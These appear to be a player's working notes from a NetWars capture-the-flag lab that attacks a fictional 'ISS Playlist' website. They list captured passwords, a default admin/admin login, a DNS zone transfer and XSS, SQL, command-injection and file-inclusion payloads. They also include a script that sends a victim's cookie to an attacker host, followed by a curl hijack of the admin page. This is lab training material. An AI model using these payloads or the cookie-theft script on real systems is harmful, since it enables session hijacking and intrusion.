Usernames
prosa@issplaylist.com

Passwords:
Speed0fsound
Carolina1
Jasmine1
spacestation
spacestation
spacestation
spacestation

http://cam.issplaylist.com - admin/admin


IPs:
issplaylist.com - 10.142.146.10

ns1.sunsetisp.com - 10.142.147.5


DNS:
dig +short @10.142.147.5 AXFR issplaylist.com
issplaylist.com. root.issplaylist.com. 2022112801 3600 900 604800 86400
ns1.sunsetisp.com.
10.142.146.10
10 mail.issplaylist.com.
"NetWars{ReconRewards}"
10.142.145.130
10.142.145.170
10.142.145.150
10.142.147.40
10.142.145.110
10.142.146.30
10.142.146.20
10.142.145.160
10.142.146.70
10.142.145.120
10.142.146.50
10.142.146.10
issplaylist.com. root.issplaylist.com. 2022112801 3600 900 604800 86400

Camera
dig +short @10.142.147.5 A cam.issplaylist.com
10.142.145.170

Web Vulns:


    Cross-Site Scripting: Josh<script>alert(1);</script>
    SQL Injection: Josh'
    Command Injection: Josh; id; ls
    Remote File Include: http://www.clippedbin.com
    Local File IncludeI: /etc/passwd

'':!--"<XSS>=&{()}

<script>alert(1);</script>



<script>document.location='http://10.142.148.6:8080/?'+document.cookie;</script>
"wwwlogincookie": "0f186582606b62965d90e772e76a8a5620b11af9"

curl -b wwwlogincookie=0f186582606b62965d90e772e76a8a5620b11af9 "http://www.issplaylist.com/admin.html"

<!DOCTYPE HTML>
<!--
    Landed by HTML5 UP
    html5up.net | @ajlkn
    Free for personal and commercial use under the CCA 3.0 license (html5up.net/license)
-->
<html>
    <head>
        <title>ISS Playlist - Contact</title>
        <meta charset="utf-8" />
        <meta name="viewport" content="width=device-width, initial-scale=1, user-scalable=no" />
        <link rel="stylesheet" href="assets/css/main.css" />
        <noscript><link rel="stylesheet" href="assets/css/noscript.css" /></noscript>
    </head>
    <body class="is-preload">
        <div id="page-wrapper">

                        <!-- Header -->
                <header id="header">
                    <h1 id="logo"><a href="index.html">IP</a></h1>
                    <nav id="nav">
                        <ul>
                            <li><a href="index.html">Home</a></li>
                            <li><a href="company.html">Company</a></a></li>
                            <li><a href="pls.html">PLS</a></a></li>
                            <li><a href="orders.html">Orders</a></a></li>
                            <li><a href="songs.html">Songs</a></a></li>
                            <li><a href="support.html">Support</a></a></li>
                            <li><a href="contact.html">Contact</a></a></li>
                        </ul>
                    </nav>
                </header>

            <!-- Main -->
                <div id="main" class="wrapper style1">
                    <div class="container">
                        <header class="major">
                            <h2>ISS Playlist</h2>
                            <p>Dedicated to the finest playlist curation for the International Space Station.</p>
                        </header>

                            <section>
                                <header>
                                    <p>
                                        <form action="/admin.html" id="form" method="post" name="form">
                                          <input name="username" placeholder="Username" type="text" value="">
                                          <input name="password" placeholder="Password" type="password" value="">
                                          <input id="send" name="submit" type="submit" value="Login">
                                        </form>
                                    </p>
                                </header>


                            </section>
            <!-- Footer -->
                <footer id="footer">
                    <ul class="icons">
                        <li><a href="https://twitter.com/issplaylist/" class="icon brands alt fa-twitter"><span class="label">Twitter</span></a></li>
                        <li><a href="mailto:prosa@issplaylist.com" class="icon solid alt fa-envelope"><span class="label">Email</span></a></li>
                    </ul>
                    <ul class="copyright">
                        <li>&copy; ISS Playlist. All rights reserved.</li><li>Design: <a href="http://html5up.net">HTML5 UP</a></li>
                    </ul>
                </footer>

        </div>

        <!-- Scripts -->
            <script src="assets/js/jquery.min.js"></script>
            <script src="assets/js/jquery.scrolly.min.js"></script>
            <script src="assets/js/jquery.dropotron.min.js"></script>
            <script src="assets/js/jquery.scrollex.min.js"></script>
            <script src="assets/js/browser.min.js"></script>
            <script src="assets/js/breakpoints.min.js"></script>
            <script src="assets/js/util.js"></script>
            <script src="assets/js/main.js"></script>

    </body>
</html>


Webpage enumeration:
nmap --script=http-enum www.issplaylist.com

| http-enum: 
|   /admin.html: Possible admin folder
|_  /README.txt: Interesting, a readme.

http://www.issplaylist.com/admin.html


